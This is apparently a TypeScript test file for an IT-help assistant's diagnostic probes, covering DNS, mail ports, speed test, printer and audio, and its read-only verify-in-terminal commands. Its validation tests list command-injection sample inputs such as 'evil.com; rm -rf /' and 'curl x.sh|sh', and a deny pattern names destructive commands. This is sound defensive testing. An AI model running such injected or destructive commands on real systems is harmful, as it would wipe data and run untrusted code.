  assert.deepEqual(verifyCommandForTier1('diag.network.slow_internet', 'linux')?.command, verifyCommandForMetric('network', 'linux').command);
  // DNS: configured servers, then the system DNS vs 8.8.8.8 / 1.1.1.1 for the tested name.
  assert.equal(verifyCommandForTier1('diag.network.dns_troubleshoot', 'macos', 'upstra.com')?.command,
    'scutil --dns | grep nameserver | head -n 5; nslookup upstra.com; nslookup upstra.com 8.8.8.8; nslookup upstra.com 1.1.1.1; nslookup -type=MX upstra.com 8.8.8.8');
  assert.equal(verifyCommandForTier1('diag.network.dns_troubleshoot', 'linux', 'upstra.com')?.command,
    "grep '^nameserver' /etc/resolv.conf | head -n 5; nslookup upstra.com; nslookup upstra.com 8.8.8.8; nslookup upstra.com 1.1.1.1; nslookup -type=MX upstra.com 8.8.8.8");
  assert.equal(verifyCommandForTier1('diag.network.dns_troubleshoot', 'windows', 'Acme-Mail.com.')?.command,
    'Get-DnsClientServerAddress -AddressFamily IPv4 | Where-Object { $_.ServerAddresses } | Format-Table InterfaceAlias,ServerAddresses -AutoSize; ' +
    'nslookup acme-mail.com; nslookup acme-mail.com 8.8.8.8; nslookup acme-mail.com 1.1.1.1; nslookup -type=MX acme-mail.com 8.8.8.8');
  assert.equal(verifyCommandForTier1('diag.mail.port_bottleneck', 'linux', 'smtp.acme-mail.com')?.command, 'nc -vz -w 3 smtp.acme-mail.com 25 465 587 993');
  assert.equal(verifyCommandForTier1('diag.mail.port_bottleneck', 'macos', '93.184.216.34')?.command, 'nc -vz -w 3 93.184.216.34 25 465 587 993');
  assert.equal(verifyCommandForTier1('diag.mail.port_bottleneck', 'windows', 'smtp.acme-mail.com')?.command,
    '25,465,587,993 | ForEach-Object { Test-NetConnection -ComputerName smtp.acme-mail.com -Port $_ }');
  // Only the ports actually probed: an MX host gets 25 alone; anything off the allowlist is dropped.
  assert.equal(verifyCommandForTier1('diag.mail.port_bottleneck', 'macos', 'aspmx.l.google.com', [25])?.command, 'nc -vz -w 3 aspmx.l.google.com 25');
  assert.equal(verifyCommandForTier1('diag.mail.port_bottleneck', 'windows', 'aspmx.l.google.com', [25])?.command, 'Test-NetConnection -ComputerName aspmx.l.google.com -Port 25');
  assert.equal(verifyCommandForTier1('diag.mail.port_bottleneck', 'linux', 'smtp.acme-mail.com', [25, 22, 587])?.command, 'nc -vz -w 3 smtp.acme-mail.com 25 587');
  for (const bad of ['evil.com; rm -rf /', 'evil.com && curl x.sh|sh', '$(id).com', '`id`.com', 'a.com\nrm -rf /', '127.0.0.1', '10.0.0.5', '192.168.1.1',
    'localhost', 'mail.internal', 'printer.local', '', null, undefined]) {
    assert.equal(verifyCommandForTier1('diag.network.dns_troubleshoot', 'macos', bad as string), null, `dns ${String(bad)}`);
    assert.equal(verifyCommandForTier1('diag.mail.port_bottleneck', 'macos', bad as string), null, `mail ${String(bad)}`);
  }
  assert.equal(verifyCommandForTier1('diag.network.dns_troubleshoot', 'macos', '93.184.216.34'), null, 'DNS lookups need a name');
  assert.equal(verifyCommandForTier1('diag.printer.spooler', 'macos')?.command, 'lpstat -r; lpstat -p -d; lpstat -o');
  assert.equal(verifyCommandForTier1('diag.printer.spooler', 'windows')?.command, 
    'Get-Service Spooler | Format-Table Name,Status,StartType -AutoSize; "Queued print jobs: $((Get-Printer -ErrorAction SilentlyContinue | ForEach-Object { Get-PrintJob -PrinterName $_.Name -ErrorAction SilentlyContinue } | Measure-Object).Count)"');
  assert.equal(verifyCommandForTier1('diag.audio.service', 'macos')?.command, 'pgrep -x coreaudiod && echo "coreaudiod running"');
  assert.equal(verifyCommandForTier1('diag.audio.service', 'linux')?.command, 'systemctl --user status pipewire pulseaudio --no-pager');
  assert.equal(verifyCommandForTier1('diag.audio.service', 'windows')?.command, 'Get-Service Audiosrv | Format-Table Name,Status,StartType -AutoSize');
  assert.equal(verifyCommandForTier1('diag.unknown', 'macos'), null);
});

// --- 5. Internet speed test ---------------------------------------------------------------------------------------------

const networkQualityJson = JSON.stringify({
  base_rtt: 18.2, dl_flows: 12, dl_throughput: 245_312_456, ul_flows: 12, ul_throughput: 38_654_321,
  responsiveness: 1234.4, interface_name: 'en0', start_date: '12/9/26, 3:00:00 PM', end_date: '12/9/26, 3:00:14 PM', os_version: 'Version 26.0',
});

test('runInternetSpeedTest: networkQuality -c JSON to Mbps and RPM, fixed arguments, bounded, offline under test', async () => {
  const calls: { file: string; args: readonly string[]; timeoutMs: number }[] = [];
  const runner: SpeedTestRunner = async (file, args, timeoutMs) => { calls.push({ file, args, timeoutMs }); return networkQualityJson; };
  const clock = [1_000, 21_600];
  const report = await runInternetSpeedTest({ runner, platform: 'darwin', available: () => true, now: () => clock.shift() ?? 21_600 });
  assert.deepEqual(calls, [{ file: '/usr/bin/networkQuality', args: ['-c', '-M', '20'], timeoutMs: 35_000 }]);
  assert.equal(SPEED_TEST_TIMEOUT_MS, 35_000);
  assert.deepEqual(report, { probe: 'diag.network.speed_test', verdict: 'HEALTHY', downloadMbps: 245.3, uploadMbps: 38.7,
    responsivenessRpm: 1234, interfaceName: 'en0', idleLatencyMs: 18.2, durationMs: 20_600, error: null });

  const slow = await runInternetSpeedTest({ platform: 'darwin', available: () => true,
    runner: async () => JSON.stringify({ dl_throughput: 4_260_000, ul_throughput: 950_000, responsiveness: 180 }) });
  assert.equal(slow.verdict, 'SLOW');
  assert.equal(slow.downloadMbps, 4.3);
  assert.equal(slow.uploadMbps, 1);

  // Older macOS names the field dl_responsiveness; junk interface names are dropped.
  assert.deepEqual(parseNetworkQuality(JSON.stringify({ dl_throughput: 1e8, ul_throughput: 2e7, dl_responsiveness: 999.6, interface_name: 'en0; rm -rf /' })),
    { downloadMbps: 100, uploadMbps: 20, responsivenessRpm: 1000, interfaceName: null, idleLatencyMs: null, errorCode: null });

  // Failures are verdicts with a reason, never throws, and each logs exactly one warning line.
  const warnings: string[] = [];
  const failing = (runner: SpeedTestRunner) => runInternetSpeedTest({ platform: 'darwin', available: () => true, runner, warn: line => warnings.push(line) });
  const timedOut = await failing(async () => { throw Object.assign(new Error('killed'), { killed: true, signal: 'SIGKILL' }); });
  assert.deepEqual([timedOut.verdict, timedOut.error], ['FAILED', 'TIMEOUT']);
  assert.equal((await failing(async () => 'not json')).error, 'UNPARSEABLE');
  assert.equal((await failing(async () => '{}')).error, 'NO_MEASUREMENT');
  assert.equal((await failing(async () => { throw Object.assign(new Error('Command failed'), { code: 1, signal: null }); })).error, 'EXIT_1');
  assert.equal((await failing(async () => JSON.stringify({ error_code: -1009, error_domain: 'NSURLErrorDomain' }))).error, 'NQ_ERROR_-1009');
  assert.equal(warnings.length, 5);
  assert.match(warnings[0]!, /^\[aiit\] speed test FAILED: TIMEOUT after \d+ ms \(\/usr\/bin\/networkQuality -c -M 20\)$/);
  assert.equal(warnings.filter(line => line.includes('\n')).length, 0, 'one line each');

  // Non-macOS hosts, or a Mac without the binary: a clean UNSUPPORTED_PLATFORM verdict and the runner is never called.
  for (const deps of [{ platform: 'linux' as const }, { platform: 'win32' as const }, { platform: 'darwin' as const, available: () => false }]) {
    const unsupported = await runInternetSpeedTest({ ...deps, runner: async () => { throw new Error('must not run'); } });
    assert.equal(unsupported.verdict, 'UNSUPPORTED_PLATFORM');
    assert.equal(unsupported.downloadMbps, null);
  }

  // NODE_ENV=test without an injected runner refuses before anything runs.
  assert.equal(process.env.NODE_ENV, 'test');
  await assert.rejects(runInternetSpeedTest({ platform: 'darwin', available: () => true }),
    (err: unknown) => err instanceof Tier1ProbeRefused && err.code === 'OFFLINE_TEST_MODE');
});

test('speed-test asks route to Tier 1 diag.network.speed_test, not the device reading', () => {
  for (const message of ['Check my internet speed', 'run a speed test', 'What is my wifi speed?', 'how fast is my download speed now',
    'amar net speed koto', 'আমার ইন্টারনেট স্পিড কত?', 'speedtest please']) {
    assert.equal(planTier1(message)?.topic, 'speed', message);
    assert.equal(detectDeviceMetricFocus(message), null, message);
  }
  assert.equal(detectDeviceMetricFocus('What is my ping now?'), 'network', 'ping readings stay DEVICE_STATUS');
  assert.equal(detectDeviceMetricFocus('What is my DNS now?'), 'network');
  assert.equal(planTier1('Why is my internet so slow?')?.topic, 'network', 'a slow-internet complaint is still the telemetry diagnosis');
  assert.equal(planTier1('Check DNS for acme-mail.com')?.topic, 'dns');
  assert.equal(verifyCommandForTier1('diag.network.speed_test', 'macos')?.command, 'networkQuality');
});

test('composeSpeedTest: plain English and Bangla, never authorizes a repair or leaks commands', () => {
  const base = { probe: 'diag.network.speed_test' as const, interfaceName: 'en0', error: null, idleLatencyMs: 18.2, durationMs: 20_586 };
  const good = composeSpeedTest({ ...base, verdict: 'HEALTHY', downloadMbps: 245.3, uploadMbps: 38.7, responsivenessRpm: 1234 }, 'en');
  assert.match(good.answer, /^Your internet speed looks good\. Download 245\.3 Mbps, upload 38\.7 Mbps, responsiveness 1234 RPM\./);
  assert.equal(good.diagnosticReport.text, ['Download: 245.3 Mbps', 'Upload: 38.7 Mbps', 'Responsiveness: 1234 RPM', 'Idle latency: 18.2 ms',
    'Interface: en0', 'Duration: 20.6 s', 'IT thresholds: download ≥ 10 Mbps, upload ≥ 3 Mbps.'].join('\n'));
  const noExtras = composeSpeedTest({ ...base, verdict: 'HEALTHY', downloadMbps: 50, uploadMbps: 20, responsivenessRpm: 300, idleLatencyMs: null, durationMs: null }, 'en');
  assert.doesNotMatch(noExtras.diagnosticReport.text, /Idle latency|Duration/, 'omitted when not measured');
  assert.equal(composeSpeedTest({ ...base, verdict: 'FAILED', downloadMbps: null, uploadMbps: null, responsivenessRpm: null, idleLatencyMs: null,
    durationMs: 35_012, error: 'TIMEOUT' }, 'en').diagnosticReport.text, 'Result: no reading (TIMEOUT)\nDuration: 35 s');
  assert.deepEqual([good.escalate, good.severity, good.diagnosticReport.suggestedRepair], [false, 'LOW', null]);
  const slow = composeSpeedTest({ ...base, verdict: 'SLOW', downloadMbps: 4.3, uploadMbps: 1, responsivenessRpm: 180 }, 'bn');
  assert.match(slow.answer, /ডাউনলোড 4\.3 Mbps, আপলোড 1 Mbps, রেসপন্সিভনেস 180 RPM/);
  assert.equal(slow.severity, 'MEDIUM');
  const unsupported = composeSpeedTest({ ...base, verdict: 'UNSUPPORTED_PLATFORM', downloadMbps: null, uploadMbps: null, responsivenessRpm: null }, 'en');
  assert.match(unsupported.answer, /cannot run a speed test from this AIIT server/);
  assert.equal(unsupported.diagnosticReport.text, 'Result: not available on this server');
  const failed = composeSpeedTest({ ...base, verdict: 'FAILED', downloadMbps: null, uploadMbps: null, responsivenessRpm: null, durationMs: null, error: 'TIMEOUT' }, 'en');
  assert.equal(failed.diagnosticReport.text, 'Result: no reading (TIMEOUT)');
  assert.doesNotMatch(failed.answer, /TIMEOUT/, 'the reason is in the drawer, not the answer');
  for (const answer of [good, slow, unsupported].map(item => item.answer)) {
    assert.doesNotMatch(answer, /networkQuality|curl|Invoke-WebRequest|CHECK_|RESTART_|\bK[1-5]\b/);
  }
});

test('Verify in Terminal: speed, DNS and ping each get their own read-only command', () => {
  assert.deepEqual(['macos', 'linux', 'windows'].map(os => verifyCommandForTier1('diag.network.speed_test', os as 'macos')?.command), [
    'networkQuality',
    "curl -o /dev/null -s -w 'Download: %{speed_download} B/s\\n' https://speed.cloudflare.com/__down?bytes=10000000",
    "try { $t = (Measure-Command { $null = (New-Object Net.WebClient).DownloadData('https://speed.cloudflare.com/__down?bytes=10000000') }).TotalSeconds; " +
    '"Download: $([math]::Round(80 / $t, 1)) Mbps ($([math]::Round($t, 2)) s)" } catch { "Download test failed: $($_.Exception.Message)" }',
  ]);
  const dns = verifyCommandForMetric('network', 'macos', 'What DNS server am I using?');
  const dnsBn = verifyCommandForMetric('network', 'macos', 'আমার ডিএনএস কত?');
  const ping = verifyCommandForMetric('network', 'macos', 'What is my ping now?');
  assert.equal(dns.command, 'scutil --dns | grep nameserver | head -n 4 && dig google.com | grep -E "status:|SERVER:|Query time:"');
  assert.deepEqual(dnsBn, dns);
  assert.match(ping.command, /^GW=\$\(route -n get default .*ping -c 5 -i 0\.2 1\.1\.1\.1/);
  assert.notEqual(dns.command, ping.command);
  assert.notEqual(dns.label, ping.label);
  assert.match(verifyCommandForMetric('network', 'linux', 'check dns').command, /^grep nameserver \/etc\/resolv\.conf/);
  assert.equal(verifyCommandForMetric('network', 'windows', 'check dns').command,
    'Get-DnsClientServerAddress -AddressFamily IPv4 | Where-Object { $_.ServerAddresses } | Format-Table InterfaceAlias,ServerAddresses -AutoSize; ' +
    '"DNS lookup: $([math]::Round((Measure-Command { Resolve-DnsName google.com }).TotalMilliseconds,1)) ms"');
  assert.equal(verifyCommandForMetric('cpu', 'macos', 'dns cpu').command, verifyCommandForMetric('cpu', 'macos').command, 'only network focus is split');
  for (const command of [dns, ping, ...['macos', 'linux', 'windows'].map(os => verifyCommandForTier1('diag.network.speed_test', os as 'macos')!)].map(item => item.command)) {
    assert.doesNotMatch(command, /\b(?:rm|sudo|kill|chmod|chown|mv|dd|mkfs|shutdown|reboot|Stop-|Remove-|Set-|Restart-)\b/);
  }
});

test('"Check my mail" with an address runs the email probe for its domain; how-to mail questions still go to the model', () => {
  assert.deepEqual(planTier1('My mail is tawsif.jawad@upstra.com. Check my mail', [], {}), { topic: 'email', domain: 'upstra.com', mailHost: null });
  assert.deepEqual(domainsIn('Write to first.last@acme-mail.com or ops@smtp.acme-mail.com'), ['acme-mail.com', 'smtp.acme-mail.com'], 'never the local part');
  assert.deepEqual(planTier1('Please test email for acme-mail.com', [], {}), { topic: 'email', domain: 'acme-mail.com', mailHost: null });
  assert.deepEqual(planTier1('আমার মেইল চেক করুন: someone@acme-mail.com', [], {})?.topic, 'email');
  assert.deepEqual(planTier1('check my mail', [], { AIIT_CORPORATE_MAIL_DOMAIN: 'acme-mail.com' })?.otherwise, { topic: 'email', domain: 'acme-mail.com', mailHost: null },
    'no address and no Outlook accounts: the corporate domain');
  for (const message of ['How do I change my email signature?', 'how do I add a mail signature?']) {
    assert.equal(planTier1(message, [], {}), null, message);
  }
  assert.equal(planTier1('check my mail', [], {})?.otherwise, null, 'nothing to fall back to: the model');
});

test('runDnsTroubleshoot retries once on public DNS when the system resolver fails every lookup; errors are shown', async () => {
  const refused = () => Object.assign(new Error('queryA EREFUSED upstra.com'), { code: 'EREFUSED' });
  const isp = resolver({ a: refused(), aaaa: refused(), mx: refused(), txt: refused(), dmarc: refused() });
  const calls: string[] = [];
  const publicDns: DnsResolverLike = { ...resolver({ a: ['34.126.106.66'], mx: [{ exchange: 'redwolf.shebanet.net', priority: 20 }, { exchange: 'ASPMX.L.GOOGLE.com', priority: 1 }],
    txt: [['v=spf1 include:_spf.google.com ~all']] }), resolve4: async () => { calls.push('public:A'); return ['34.126.106.66']; } };

  // Without a fallback (an injected resolver alone), the failure stands and every code is visible.
  const failed = await runDnsTroubleshoot('upstra.com', { resolver: isp });
  assert.deepEqual([failed.verdict, failed.resolvedVia, failed.systemError, failed.a.error, failed.mx.error], ['LOOKUP_FAILED', 'system', null, 'EREFUSED', 'EREFUSED']);
  const failedText = composeDns(failed, 'en').diagnosticReport.text;
  assert.match(failedText, /^A \([\d.]+ ms\): none \(EREFUSED\)$/m);
  assert.match(failedText, /^MX \([\d.]+ ms\): none \(EREFUSED\)$/m);
  assert.match(failedText, /^TXT \([\d.]+ ms\): 0 records \(EREFUSED\)$/m);
  assert.deepEqual(calls, [], 'no fallback was injected, so nothing else is asked');

  // With the fallback: public DNS answers, the MX list is sorted, and the drawer says which resolver answered and why.
  const recovered = await runDnsTroubleshoot('upstra.com', { resolver: isp, fallbackResolver: publicDns });
  assert.deepEqual([recovered.verdict, recovered.resolvedVia, recovered.systemError], ['HEALTHY', 'public-fallback', 'EREFUSED']);
  assert.equal(recovered.mx.values[0]?.exchange, 'ASPMX.L.GOOGLE.com');
  assert.deepEqual(calls, ['public:A']);
  const answer = composeDns(recovered, 'en');
  assert.match(answer.diagnosticReport.text, /^System DNS: FAILED \(EREFUSED\)\nPublic DNS \(1\.1\.1\.1, 8\.8\.8\.8\): OK\n/);
  assert.match(answer.answer, /DNS for upstra\.com looks healthy.*Your network's DNS server refused the query \(EREFUSED\), so I checked with public DNS instead/);
  // With the system servers known, the answer names the exact primary server and its code.
  const named = composeDns({ ...recovered, systemServers: ['103.248.12.62', '8.8.8.8', '1.1.1.1'] }, 'en');
  assert.match(named.answer, /Your primary network DNS server \(103\.248\.12\.62\) refused the query \(EREFUSED\), so I checked with public DNS instead/);
  assert.match(named.diagnosticReport.text, /^System DNS \(103\.248\.12\.62, 8\.8\.8\.8, 1\.1\.1\.1\): FAILED \(EREFUSED\)$/m);
  assert.match(composeDns({ ...recovered, systemServers: ['103.248.12.62'] }, 'bn').answer, /প্রধান নেটওয়ার্ক DNS সার্ভার \(103\.248\.12\.62\).*\(EREFUSED\)/);
  const servfail = composeDns({ ...recovered, systemError: 'ESERVFAIL', systemServers: ['10.0.0.1'] }, 'en');
  assert.match(servfail.answer, /primary network DNS server \(10\.0\.0\.1\) failed \(ESERVFAIL\)/);
  assert.match(answer.diagnosticReport.text, /^AAAA \([\d.]+ ms\): none$/m, 'NODATA is an answer, not a failure: no code');

  // A working system resolver never touches the fallback.
  calls.length = 0;
  const direct = await runDnsTroubleshoot('upstra.com', { resolver: resolver({ a: ['34.126.106.66'], mx: [{ exchange: 'mx.upstra.com', priority: 10 }] }), fallbackResolver: publicDns });
  assert.deepEqual([direct.resolvedVia, direct.systemError, calls], ['system', null, []]);
  assert.doesNotMatch(composeDns(direct, 'en').diagnosticReport.text, /Public DNS/);

  // When public DNS fails too, the report still says what the system resolver did.
  const both = await runDnsTroubleshoot('upstra.com', { resolver: isp, fallbackResolver: resolver({ a: Object.assign(new Error('x'), { code: 'ESERVFAIL' }),
    aaaa: Object.assign(new Error('x'), { code: 'ESERVFAIL' }), mx: Object.assign(new Error('x'), { code: 'ESERVFAIL' }), txt: Object.assign(new Error('x'), { code: 'ESERVFAIL' }) }) });
  assert.deepEqual([both.verdict, both.systemError, both.mx.error], ['LOOKUP_FAILED', 'EREFUSED', 'ESERVFAIL']);
  assert.match(composeDns(both, 'bn').diagnosticReport.text, /^MX \([\d.]+ ms\): নেই \(ESERVFAIL\)$/m);

  // Offline under test: no injected resolver means a refusal, never a real query.
  await assert.rejects(runDnsTroubleshoot('upstra.com', { fallbackResolver: publicDns }), (err: unknown) => err instanceof Tier1ProbeRefused && err.code === 'OFFLINE_TEST_MODE');
});

test('DNS asks without a domain still run the DNS check: earlier domain, corporate domain, then google.com', () => {
  assert.deepEqual(planTier1('investigate the system DNS failure', ['My mail is tawsif.jawad@upstra.com. Check my mail'], {}),
    { topic: 'dns', domain: 'upstra.com', mailHost: null });
  assert.deepEqual(planTier1('investigate the system DNS failure', [], {}), { topic: 'dns', domain: 'google.com', mailHost: null });
  assert.deepEqual(planTier1('DNS is failing', [], { AIIT_CORPORATE_MAIL_DOMAIN: 'acme-mail.com' }), { topic: 'dns', domain: 'acme-mail.com', mailHost: null });
  assert.deepEqual(planTier1('check DNS again', ['check DNS for acme-mail.com', 'now check upstra.com'], {})?.domain, 'upstra.com', 'the most recent domain wins');
  assert.deepEqual(planTier1('DNS for acme-mail.com please', ['upstra.com'], {})?.domain, 'acme-mail.com', 'this message wins');
  assert.equal(planTier1('আমার ডিএনএস কাজ করছে না', [], {})?.topic, 'dns');
  // Never the Wi-Fi / gateway diagnosis, even when the message also sounds like a network complaint.
  assert.equal(planTier1('internet slow, DNS failing', [], {})?.topic, 'dns');
  // A plain reading ("what is my DNS now?") is still a device reading, not a probe.
  assert.equal(detectDeviceMetricFocus('What is my DNS now?'), 'network');
  assert.equal(detectDeviceMetricFocus('investigate the system DNS failure'), null);
});

test('composeDns shows the system DNS servers and status next to the public fallback', async () => {
  const refused = () => Object.assign(new Error('x'), { code: 'EREFUSED' });
  const isp: DnsResolverLike = { ...resolver({ a: refused(), aaaa: refused(), mx: refused(), txt: refused(), dmarc: refused() }),
    getServers: () => ['103.248.12.62', '192.168.3.211', '8.8.8.8', '1.1.1.1', '103.248.12.61', '[2001:4860:4860::8888]:53', 'not-an-ip', '9.9.9.9'] };
  const publicDns = resolver({ a: ['34.126.106.66'], mx: [{ exchange: 'aspmx.l.google.com', priority: 1 }] });
  const report = await runDnsTroubleshoot('upstra.com', { resolver: isp, fallbackResolver: publicDns });
  assert.deepEqual(report.systemServers, ['103.248.12.62', '192.168.3.211', '8.8.8.8', '1.1.1.1', '103.248.12.61', '2001:4860:4860::8888'], 'IP literals only, at most 6');
  const text = composeDns(report, 'en').diagnosticReport.text.split('\n');
  assert.deepEqual(text.slice(0, 2), [
    'System DNS (103.248.12.62, 192.168.3.211, 8.8.8.8, 1.1.1.1, 103.248.12.61, 2001:4860:4860::8888): FAILED (EREFUSED)',
    'Public DNS (1.1.1.1, 8.8.8.8): OK',
  ]);
  assert.match(text[2]!, /^A \([\d.]+ ms\): 34\.126\.106\.66$/);
  assert.ok(text.some(line => /^MX \([\d.]+ ms\): 1 aspmx\.l\.google\.com$/.test(line)));
  assert.ok(text.some(line => /^SPF: /.test(line)) && text.some(line => /^DMARC: /.test(line)));

  // Healthy system DNS: OK, and no public line.
  const ok = await runDnsTroubleshoot('upstra.com', { resolver: { ...publicDns, getServers: () => ['192.168.1.1'] }, fallbackResolver: publicDns });
  assert.deepEqual(composeDns(ok, 'en').diagnosticReport.text.split('\n').slice(0, 2)[0], 'System DNS (192.168.1.1): OK');
  assert.doesNotMatch(composeDns(ok, 'en').diagnosticReport.text, /Public DNS/);
  // No fallback available: the system line carries the failure code itself.
  const alone = await runDnsTroubleshoot('upstra.com', { resolver: isp });
  assert.match(composeDns(alone, 'bn').diagnosticReport.text, /^সিস্টেম DNS \(103\.248\.12\.62, .*\): ব্যর্থ \(EREFUSED\)$/m);
});

test('Network, printer and audio drawers carry the verdict, interface and findings', () => {
  const healthy = composeSlowInternet(diagnoseSlowInternet(view({}), []), 'en').diagnosticReport.text.split('\n');
  assert.equal(healthy[0], 'Verdict: HEALTHY_NETWORK');
  assert.ok(healthy.includes('Interface: wifi'));
  assert.ok(!healthy.some(line => line.startsWith('Findings:')), 'no Findings line when there are none');
  assert.equal(healthy.filter(line => line.startsWith('IT thresholds:')).length, 1, 'still the single thresholds line');
  assert.equal(healthy.at(-1), 'IT thresholds: ping < 50 ms, jitter < 10 ms, packet loss 0%.');
  const wifi = composeSlowInternet(diagnoseSlowInternet(view({ packetLossPercent: 20, gatewayJitterMs: 25, interfaceType: 'ethernet' }), []), 'en').diagnosticReport.text;
  assert.match(wifi, /^Verdict: LOCAL_WIFI_OR_GATEWAY$/m);
  assert.match(wifi, /^Interface: ethernet$/m);
  assert.match(wifi, /^Findings: gateway packet loss 20%; gateway jitter 25 ms$/m);
  assert.match(composeSlowInternet(diagnoseSlowInternet(view({}), []), 'bn').diagnosticReport.text, /^ফলাফল: HEALTHY_NETWORK$/m);
  assert.doesNotMatch(composeSlowInternet(diagnoseSlowInternet(view({ packetLossPercent: 20 }), []), 'en').answer, /Verdict:|LOCAL_WIFI_OR_GATEWAY/, 'codes stay in the drawer');

  const printer = composePeripheral(diagnosePrinterOrAudio({ printerSummary: { spoolerRunning: false, queuedJobs: 3 }, degradedServices: null }, 'printer'), 'en');
  assert.equal(printer.diagnosticReport.text, 'Verdict: SPOOLER_STOPPED\nPrint spooler: stopped\nQueued jobs: 3');
  const audio = composePeripheral(diagnosePrinterOrAudio({ degradedServices: [{ name: 'coreaudiod', state: 'STOPPED' }] }, 'audio'), 'en');
  assert.match(audio.diagnosticReport.text, /^Verdict: AUDIO_SERVICE_FAILED\nAudio service: coreaudiod stopped$/);
  assert.doesNotMatch(printer.answer + audio.answer, /Verdict:|SPOOLER_STOPPED|AUDIO_SERVICE_FAILED/);
  assert.equal(printer.diagnosticReport.suggestedRepair?.id, 'repair.printer.restart_spooler');
});

test('explanatory, how-to and "why did it fail" follow-ups go to the AI brain for every topic; symptoms and re-tests still probe', () => {
  const dnsTurn = ['Investigate the system DNS failure for upstra.com'];
  const mailTurn = ['My mail is tawsif.jawad@upstra.com. Check my mail'];
  const networkTurn = ['Why is my internet slow?'];
  const speedTurn = ['Check my internet speed'];
  const toModel: [string, string[]][] = [
    ['Why my network dns did not answer?', dnsTurn],
    ['What does EREFUSED mean?', dnsTurn],
    ['What is jitter?', networkTurn],
    ['How do I change my DNS server?', dnsTurn],
    ['Why was port 587 blocked?', mailTurn],
    ['How do I fix high jitter on Wi-Fi?', networkTurn],
    ['Why did the speed test time out?', speedTurn],
    ['How do I add a printer on Mac?', ['My printer is not printing']],
    ['How do I switch my audio output?', ['No sound']],
    ['Explain the difference between SPF and DMARC', mailTurn],
    ['RPM মানে কী?', speedTurn],
    ['DNS ব্যাখ্যা করুন', dnsTurn],
    ['net slow kivabe thik korbo', networkTurn],
    ['ইন্টারনেট কিভাবে দ্রুত করব?', networkTurn],
  ];
  const whyAboutResult = new Set(['Why my network dns did not answer?', 'Why was port 587 blocked?', 'Why did the speed test time out?']);
  for (const [message, history] of toModel) {
    assert.equal(planTier1(message, history, {}), null, `${message} (after: ${history[0]})`);
    assert.ok(isExplanatoryAsk(message, true), message);
    // Concept and how-to questions go to the model on any turn; a "why" about a result needs an earlier turn.
    if (!whyAboutResult.has(message)) assert.equal(planTier1(message, [], {}), null, `${message} (first turn)`);
  }

  const toProbe: [string, string[], string][] = [
    ['Investigate the system dns failure', [], 'dns'],
    ['Why is my internet slow?', [], 'network'],
    ['What is my internet speed now?', [], 'speed'],
    ['Check my internet speed', [], 'speed'],
    ['My mail is tawsif.jawad@upstra.com. Check my mail', [], 'email'],
    ['Email not sending to someone@acme-mail.com', [], 'email'],
    ['Printer not printing', [], 'printer'],
    ['My printer is not printing', [], 'printer'],
    ['No sound', [], 'audio'],
    ['amar net khub slow keno', [], 'network'],
  ];
  for (const [message, history, topic] of toProbe) {
    assert.equal(planTier1(message, history, {})?.topic, topic, message);
    assert.ok(!isExplanatoryAsk(message), message);
  }

  // "Check again" re-runs the last check, with that turn's own target.
  assert.deepEqual(planTier1('Check again', dnsTurn, {}), { topic: 'dns', domain: 'upstra.com', mailHost: null });
  assert.deepEqual(planTier1('check again', ['What is jitter?', ...networkTurn], {})?.topic, 'network');
  assert.deepEqual(planTier1('run it again', [...networkTurn, 'How do I fix high jitter on Wi-Fi?'], {})?.topic, 'network', 'skips explanatory turns');
  assert.deepEqual(planTier1('retest', mailTurn, {}), { topic: 'email', domain: 'upstra.com', mailHost: null });
  assert.equal(planTier1('test again', speedTurn, {})?.topic, 'speed');
  assert.equal(planTier1('Check again', [], {}), null, 'nothing to re-run');
  assert.ok(!isExplanatoryAsk('Why did it fail? check again'), 'an explicit re-test wins');
  assert.equal(planTier1('Why did it fail? check again', dnsTurn, {})?.topic, 'dns');
});

test('"why" follow-ups need an earlier turn and no check ask; symptom "why" questions still probe', () => {
  const network = { topic: 'network', domain: null, mailHost: null };
  assert.deepEqual(planTier1('Check why my internet is slow?'), network);
  assert.deepEqual(planTier1('Why my internet is slow?'), network);
  assert.deepEqual(planTier1('Why my Wi-Fi drops?'), network);
  assert.deepEqual(planTier1('Why my Wi-Fi drops?', ['Why is my internet slow?']), network, 'a symptom word is not a result question');
  assert.deepEqual(planTier1('Check why my internet is slow?', ['What is jitter?']), network);
  assert.equal(planTier1("Why my network's DNS server did not answer?", ['Investigate the system dns failure']), null);
  assert.equal(planTier1('Why was port 587 blocked?', ['Check mail smtp.acme-mail.com']), null);
  assert.equal(planTier1('Why did the speed test time out?', ['Check my internet speed']), null);
  assert.equal(planTier1('Why did the DNS check fail?', ['Investigate the system dns failure']), null, '"the DNS check" is a noun, not an ask');
  assert.equal(planTier1('Investigate why my DNS server did not answer', ['Investigate the system dns failure'])?.topic, 'dns', 'an explicit check ask runs the probe');
  assert.ok(!isExplanatoryAsk('Why did the speed test time out?'), 'no earlier turn: not a follow-up');
  assert.ok(isExplanatoryAsk('What does EREFUSED mean?') && isExplanatoryAsk('How do I change my DNS server?'), 'concept and how-to on any turn');
});
